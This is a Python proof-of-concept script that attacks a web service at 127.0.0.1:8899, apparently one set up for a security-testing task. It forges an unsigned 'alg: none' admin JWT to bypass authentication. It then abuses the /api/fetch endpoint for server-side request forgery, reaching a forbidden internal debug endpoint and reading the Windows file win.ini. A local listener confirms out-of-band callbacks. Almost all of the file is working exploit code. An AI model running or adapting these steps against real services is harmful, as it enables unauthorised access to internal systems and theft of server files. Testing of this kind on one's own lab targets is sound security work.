#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SSRF PoC against the ACTUAL task target http://127.0.0.1:8899"""
import base64, json, threading, http.server, urllib.error, urllib.parse, urllib.request
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # ignore env proxy
B = "http://127.0.0.1:8899"
def get(url, headers=None, timeout=10):
    req = urllib.request.Request(url, headers=headers or {})
    try:
        with OPENER.open(req, timeout=timeout) as r:
            return r.status, r.read(4096).decode("utf-8", "replace"), dict(r.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read(4096).decode("utf-8", "replace"), dict(e.headers)
    except Exception as e:
        return None, "%s: %s" % (type(e).__name__, e), {}
def b64(o): return base64.urlsafe_b64encode(json.dumps(o).encode()).rstrip(b"=").decode()
AUTH = {"Authorization": "Bearer " + b64({"alg":"none"}) + "." + b64({"sub":"admin"}) + "."}

print("server:", get(B + "/")[2].get("Server"))
print("\n[A] unauth /api/fetch:", get(B + "/api/fetch?url=http://127.0.0.1:8899/health")[0:2])
print("\n[B] /api/fetch?url=loopback /health:")
print(get(B + "/api/fetch?url=" + urllib.parse.quote("http://127.0.0.1:8899/health", safe=""), AUTH)[0:2])
print("\n[C] direct /api/internal/debug (expect 403):", get(B + "/api/internal/debug")[0:2])
print("\n[D] SSRF -> internal /api/internal/debug:")
print(get(B + "/api/fetch?url=" + urllib.parse.quote("http://127.0.0.1:8899/api/internal/debug", safe=""), AUTH)[0:2])
print("\n[E] SSRF -> file:///c:/windows/win.ini:")
print(get(B + "/api/fetch?url=" + urllib.parse.quote("file:///c:/windows/win.ini", safe=""), AUTH)[1][:200])

hits = []
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        hits.append((self.command, self.path, dict(self.headers)))
        self.send_response(200); self.end_headers(); self.wfile.write(b"oast-ok")
    def log_message(self, *a): pass
srv = http.server.HTTPServer(("127.0.0.1", 0), H); port = srv.server_address[1]
threading.Thread(target=srv.serve_forever, daemon=True).start()
print("\n[F] OAST on 127.0.0.1:%d" % port)
print(get(B + "/api/fetch?url=" + urllib.parse.quote("http://127.0.0.1:%d/oast/target8899" % port, safe=""), AUTH)[0:2])
print("OAST hits:", hits)
